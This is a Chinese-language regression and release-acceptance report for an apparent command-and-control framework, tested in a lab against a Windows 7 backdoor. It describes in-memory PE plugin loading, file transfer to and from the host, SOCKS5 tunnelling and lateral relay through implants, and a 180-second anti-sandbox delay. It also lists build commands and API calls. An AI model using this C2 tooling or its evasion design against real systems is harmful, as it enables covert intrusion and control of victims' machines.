# SDK 同步修复回归联调（2026-12-05）

本文记录 **SDK 与 master 能力同步修复**在真实测试环境中的回归联调结果，覆盖
`fs_proto_v2` 合规收紧、文件节点 `ListObjects` 错误映射修复、bof-pe（`filetype=pe`）
插件加载、0xAB 插件治理，以及代理节点 HEAD 能力（端口探测、固定目标探测、
客户端换票、互联通道/上游出口、SOCKS5 动态目标）。

## 1. 范围与结论

| 修复项 | 联调结论 |
|---|---|
| 文件节点 `fs_proto_v2` 必需 + `workercheck` 收紧 | **通过**：旧 `workercheck` 对旧 fileworker 报 `不合规（ListObjects Internal）`；换用 HEAD 构建的 `workercheck` + 修复后 fileworker，判 **合规（L3）** |
| 内置 fileworker `ListObjects` 未知分区改 `InvalidArgument` | **通过**：`workercheck` 由 `[FAIL] ListObjects 节点故障或内部错误：Internal` 变为 `[PASS] ListObjects 以 InvalidArgument 应答（方法存在）` |
| bof-pe（`filetype=pe`）插件链 | **通过**：Windows 7 主机内存加载 PE 插件并回显输出；长跑 PE 插件可经 0xAB `list` 观测、`kill` 终止，原 0xA8 结果回带终止说明与已收集输出 |
| 文件数据面（0xA5/0xA6） | **通过**：操作员直传 → file 桶 → 投递 Win7 → HostExec 校验落地内容；Win7 回传 → sync 列表 → 直传拉回内容校验 |
| 代理 HEAD 能力 | **通过**：workercheck L3；端口推荐/校验；固定目标转发换票；`ProbeForwardTarget` 的 `mode=port`/`mode=socks5`；互联通道 + 上游出口固定目标/SOCKS5 数据面；经 Win7 后门的 SOCKS5；lateral 门控负向用例 |
| beacon 任务类型 | **通过**：0xA1 / 0xA5 / 0xA6 / 0xA8 / 0xAB / 0xB9 实测 |
| 主机会话树 / 拓扑聚合 | **通过**：`/c2/host/tree` 与 `/c2/topology/graph` 正常返回 |

## 2. 环境

| 角色 | 地址 | 说明 |
|---|---|---|
| 测试平台 VM | `192.168.178.155`（Ubuntu，root） | systemd 托管 master + http 监听器 + file/pty/nc/proxy 节点；另有交互测试的 tcp 监听器与 proxy-b |
| Windows 7 被测机 | 实际 DHCP 地址 `192.168.178.166`（用户提供的信息为 `.164`，DHCP 已变更；主机会话记录里的 `local_ip` 仍为 `.164`） | 预置 `beacon-debug.exe` 已上线；SSH 服务由用户安装。主机 caps 含 `bof_pe_v1`/`plugin_ctl_v1`/`token_ops_v1`/`proxy_stream_key_v1`/`proxy_socks_v1`/`proxy_relay_v1` 等 |
| 目标 HTTP 服务 | `http://192.168.178.155:18899/` | `python3 -m http.server`，内容 `XUANTONG-PROXY-OK` |

本次联调涉及的构建与替换（均在测试 VM 上完成，不影响 master 台账/数据库结构）：

| 构建物 | 来源 | 说明 |
|---|---|---|
| `/tmp/xt-workercheck` | HEAD SDK `sdk/cmd/workercheck` | 含文件节点 `fs_proto_v2` 校验；对全部节点执行 |
| `fileworker`（替换 `file-final`） | HEAD `internal/fileworker/rpcserver`（`ListObjects` 修复） | 备份 `xuantong-fileworker.bak-fixcheck-*`；数据库未动 |
| `proxy_worker`（替换 `proxy-final` 与 `proxy-b`） | HEAD `internal/proxyworker/forward/**`（48b4d8e 的固定目标探测等） | 备份 `xuantong-proxy-worker.bak-head-*` |
| master / 其余节点 | 保持 2026-12-05 08:41 部署版本 | 本轮 SDK 修复不涉及这些二进制；代理探测扩展由新 proxy 节点 + 既有 master 转发路径验证 |

## 3. 关键证据

### 3.1 文件节点合规：修复前后对比

修复前（旧 fileworker + HEAD workercheck）：

```
[FAIL    ] ListObjects          节点故障或内部错误：Internal
结论：不合规
```

替换为 HEAD 构建的 fileworker 后（`systemctl restart xuantong-fileworker`）：

```
[PASS    ] ListObjects          以 InvalidArgument 应答（方法存在）
...
结论：合规（L3）
```

全部节点最终 `workercheck`（HEAD SDK，逐类）：

```
listener :7910 结论：合规（L3）
file     :7920 结论：合规（L3）
pty      :7930 结论：合规（L3）
nc       :7940 结论：合规（L3）
proxy    :7950 结论：合规（L3）
proxy-b  :7951 结论：合规（L3）
```

`file-final` 台账 `features=['cred_handshake_v1','fs_proto_v2','cred_store_v1']`，
与 master 的文件/注入链路双侧校验一致。

### 3.2 文件投递 / 回传（Win7）

- 操作员直传上传：`POST /c2/filegrant {kind:"file",direction:"push"}` → 文件节点
  `/api/v1/object`（`X-VB-Cred` + multipart `offset=0`）→ `{"msg":"文件上传成功","received":21}`。
- `POST /c2/uploadtohost?fileworker=file-final` → 任务 0xA5 结果 `上传成功！`；
  随后 `HostExec shell type C:\Users\dev\Desktop\xt-e2e.txt` 回显
  `XUANTONG-FILE-E2E-OK`（内容一致）。
- Win7 侧生成文件后 `POST /c2/downfileonhost?fileworker=file-final` → 0xA6 结果
  `下载成功！`；`/c2/syncfilelist` 出现 `xt-e2e-dl.txt`；
  用 `FileGrant(kind:"sync",direction:"pull")` 直传拉回，内容为 `XUANTONG-DOWNLOAD-OK`。

### 3.3 bof-pe 插件加载与 0xAB 治理（Win7）

- 用 mingw 交叉编译 x64 PE DLL（导出 `go(char*,int)` 与 `BeaconPrintf` 占位），
  `config.json` 为 `filetype:"pe", executor:"pe", arch:"x64", entry:"go"`，
  经 `plugininfo` 加工登记成功。
- 短插件 0xA8 结果：`PE-PLUGIN-E2E-OK（插件编号 #1）`。
- 长跑插件（入口 `Sleep(120000)`）：
  - 0xAB `list` → `{"running":[{"id":2,"kind":"pe","entry":"go","started_at":...,"phase":"entry","output_bytes":17}]}`；
  - 0xAB `kill 2` → `终止信号已发出（插件编号 #2）`；
  - 原 0xA8 任务结果 → `PE-LONG-RUN-START ... 已被操作员强制终止 ...（插件编号 #2）`；
  - kill 后再次 `list` → `{"running":[]}`。

### 3.4 代理节点（HEAD 构建）

- 端口探测：`/c2/proxy/port/recommend` 返回 `available=true` 的空闲端口；
  `/c2/proxy/port/check` 对空闲端口 `available=true`、被占用端口返回
  `available=false` 且原因可读（`bind: address already in use`）。
- 固定目标转发（`mode=port/exit_mode=worker`）：
  - 未换票直连被拒（连接被重置）；
  - `GET <route_path>/auth?forward_id=...` + `X-VB-Fwd-Key` 换票 200；
  - 同源 IP 再连转发端口 → `XUANTONG-PROXY-OK`。
- `ProbeForwardTarget`：
  - `mode=port` 固定目标转发 → `探测成功，rtt_ms=0`（**在旧 proxy 节点上会返回
    `该转发不是 SOCKS5 转发（mode=port）…`，替换 HEAD 节点后通过**）；
  - `mode=socks5` → `探测成功`。
- 互联通道：`/c2/proxy/link/create` 创建成功（创建时完成 SOCKS5 握手校验）；
  经通道的 `mode=socks5/exit=upstream` → `curl --socks5` 返回 `XUANTONG-PROXY-OK`；
  经通道的 `mode=port/exit=upstream` 换票后 → `XUANTONG-PROXY-OK`。
- 经 Win7 后门的 SOCKS5（`mode=socks5/exit_mode=beacon`）：控制隧道 `forwarding`，
  `curl --socks5 <forward_id>:<client_key>@<proxy>:<port>` → `XUANTONG-PROXY-OK`；
  错误口令连接被拒且不触发后端拨号。
- 负向：直连主机（非内网叶子）要求 `relay_transport=lateral` 被 master 拒绝；
  旧代理节点对 `mode=port` 探测的降级行为也复现（升级前返回可读业务失败）。

### 3.5 beacon 任务

`0xA1` 命令、`0xA5`/`0xA6` 文件、`0xA8` 插件、`0xAB` 插件治理均通过；
`0xB9 status` 回显 `当前身份：进程自身（无模拟）`。主机会话树与拓扑接口返回
`host/tree roots=2 total=2`、`topology nodes=4 edges=2`。

## 4. 已知限制与未覆盖项

- **lateral 正向中继**：首轮回归时环境的监听器与后门为 2026-12-03 构建，早于
  代理横向中继（`transport=lateral`）的 2026-12-04 提交，因此当时只验证了门控负向
  用例。该空白已在 §6 发布级验收中补齐：用全量 HEAD 构建的监听器现场编译新叶子载荷，
  `relay_transport=lateral` 的 SOCKS5 数据面实测通过。
- **master/监听器构建版本**：首轮回归使用 08:41 构建的 master；§6 发布级验收已
  全量重建 master、监听器、五类 worker、SDK 示例节点与前端并复跑验收矩阵（通过），
  该构建版本限制随之解除。
- **Windows 7 实际 IP 与提供信息不一致**：DHCP 分配为 `192.168.178.166`，主机台账
  仍显示加入时的 `192.168.178.164`（回连为主动出站，不影响会话）。
- 测试环境保留了本轮创建的转发/互联通道记录（仅测试数据）；fileworker 与 proxy
  二进制各留有 `.bak-fixcheck-*` / `.bak-head-*` 备份，可回滚。联调中误启动的重复
  leaf 进程已停止，原有两个 leaf 进程保持原状。

## 5. 复现要点

```bash
# 在测试 VM 上
SRC=/opt/xt-build-hostonly-20261205
export PATH=/opt/go1.27.4/bin:$PATH GOFLAGS=-mod=vendor CGO_ENABLED=1
# 1) 构建 HEAD workercheck 与 fileworker
(cd "$SRC/sdk" && go build -trimpath -o /tmp/xt-workercheck ./cmd/workercheck)
(cd "$SRC" && go build -trimpath -o /opt/xt-final/deploy/fileworker/xuantong-fileworker.new ./cmd/fileworker)
# 2) 替换并重启 fileworker 后跑合规模板
systemctl restart xuantong-fileworker
/tmp/xt-workercheck -addr 127.0.0.1:7920 -key "$(cat /opt/xt-final/deploy/fileworker/key.txt)" -kind file

# 3) 文件投递/回传的关键调用（token 按控制台登录获取）
#    POST /api/v1/c2/filegrant      {kind:"file",direction:"push",filename:"xt-e2e.txt"}
#    POST <api_addr>/api/v1/object  (X-VB-Cred + multipart offset=0 + file)
#    POST /api/v1/c2/uploadtohost?fileworker=file-final {id,target_path,filename,filetime}
#    POST /api/v1/c2/downfileonhost?fileworker=file-final {id,target_path}
#    POST /api/v1/c2/syncfilelist?fileworker=file-final

# 4) 代理：端口探测/固定目标探测/SOCKS5
#    POST /api/v1/c2/proxy/port/recommend {"worker":"proxy-final"}
#    POST /api/v1/c2/proxy/create {"worker":"proxy-final",...,"mode":"port","exit_mode":"worker"}
#    GET  <route_path>/auth?forward_id=<id>   (X-VB-Fwd-Key: <client_key>) → ticket
#    curl -x socks5h://<forward_id>:<client_key>@<proxy>:<port> http://<target>/
#    POST /api/v1/c2/proxy/probe {"worker":"proxy-final","forward_id":...,"target":...}
```

## 6. 发布级验收（全量 HEAD 构建，2026-12-05）

首轮回归后，按发布级要求把测试平台整体替换为**当前工作区 HEAD 全量构建**
（含本批未提交修复），重新生成后门并复跑验收矩阵，全部通过。

### 6.1 构建与部署

- 后端：从 HEAD 源码在测试 VM 上构建 6 个节点 + SDK 示例监听器 + `workercheck`
  （`-mod=vendor -trimpath`）。SHA256 前 8 位：
  master `abcac9f8`、http_bind_worker `69472b65`、pty_worker `eb020c21`、
  fileworker `ca7804b4`、nc_worker `bbe5be31`、proxy_worker `ee7ed880`、
  tcp listener `a121c501`、workercheck `fdccee3e`。
- 前端：`npm run build`（HEAD 源码）后嵌入 master；`/app/` 返回
  `assets/index-BtGDi8Jy.js`，`host-*.js` 含 `xt_host_topology_motion` 标记。
- 部署：旧二进制备份为 `*.bak-release-<ts>` 后通过 systemd 全量重启；master
  `/app/` 200、登录成功、节点台账 7 个 online，6 类 gRPC 实例 `workercheck` 全部 L3。
- 后门：用 HEAD 监听器重新生成 Windows x64 载荷（`legacy_windows`+`nocgo`+
  `file_transport_ws`，Go 1.20.14 / PE32+），在 Win7 上替换旧后门并上线；caps 共
  20 项（含 `bof_pe_v1`、`plugin_ctl_v1`、`token_ops_v1`、`file_proto_v2`、
  `proxy_socks_v1`、`proxy_relay_v1` 等）。
- **重要现象**：内置后门模板启动时带 **180 秒反沙箱时钟检测延时**
  （`sandboxDelaySeconds=180`），新载荷首次上线需等待约 3 分钟；横向叶子载荷同样
  有该延时。首轮排查时曾误以为新载荷不联网，定位后确认属既有设计，验收脚本已把
  等待窗口放宽。

### 6.2 验收矩阵（全 HEAD 部署 + HEAD 后门）

| 项 | 结果 |
|---|---|
| `workercheck`：listener / file / pty / nc / proxy / proxy-b | **6/6 合规（L3）** |
| 文件面：直传→0xA5→HostExec 内容校验；0xA6→sync 列表→直传拉回内容校验 | **通过** |
| bof-pe：短插件 0xA8 输出 `PE-PLUGIN-E2E-OK`；长跑插件 0xAB list/kill + 0xA8 终态含终止说明 | **通过** |
| 代理：端口推荐/校验、固定目标换票、`ProbeForwardTarget` mode=port/socks5、互联通道上游 SOCKS5、经后门 SOCKS5、错误口令拒绝、lateral 门控负向 | **通过** |
| **横向中继正向**：`relay_transport=lateral` 的 SOCKS5 转发 → `forwarding`；`curl --socks5` → `XUANTONG-PROXY-OK`；任务日志 parent `0xB6 横向链路中继已启动`、leaf `0xB5 转发已建立` | **通过** |
| beacon 任务：0xA1 / 0xA5 / 0xA6 / 0xA8 / 0xAB / 0xB9 | **通过** |
| 主机会话树 / 拓扑聚合 | 正常（5 nodes / 3 edges / online 3 / active link 1） |

横向叶子由 HEAD 监听器现场编译（8,044,807 字节，sha256 `273c5205…`），叶子主机
上线后 `entry=lateral` 且 caps 含 `proxy_relay_v1`。

### 6.3 门禁

- SDK：`fmtcheck` 通过；`go test ./...` 全绿；`sdkguide -check` 通过；
  `specgen` 无漂移（`sdk/spec/rpc-manifest.json` 未变）。
  `go vet ./...` 仅剩既有 `sdk/bof` 的 `unsafe.Pointer` 提示（历史已按例外处理，
  与本批无关）。
- 主仓：`go build ./...` 通过；`go test ./...` 在 Windows 上仅
  `pkg/model` 的 `TestCheckpointTruncatesWAL` 因临时 SQLite 文件句柄未及时释放导致
  清理失败——同一份 HEAD 源码在 Linux 测试 VM 上 `ok xuantong/pkg/model`，属 Windows
  环境既有限制，与本批变更无关；受影响包（fileworker / httpworker builder / master
  api）与 SDK 全绿。
- 前端：`npm run build` OK；`npm run lint` 0 error；`vitest` **43 files / 398 tests**
  全部通过。
- OpenSpec：`openspec validate --all` → **45 项通过，0 失败**。

### 6.4 发布结论

本批变更（文件节点合规修复 + `ListObjects` 错误映射 + SDK 文档/校验器同步）在
全量 HEAD 构建上通过发布级验收：协议、任务格式、数据库结构均无变更，可兼容既有
台账与旧后门；测试环境保留 `*.bak-release-*` 备份与验收用测试转发/链路记录。
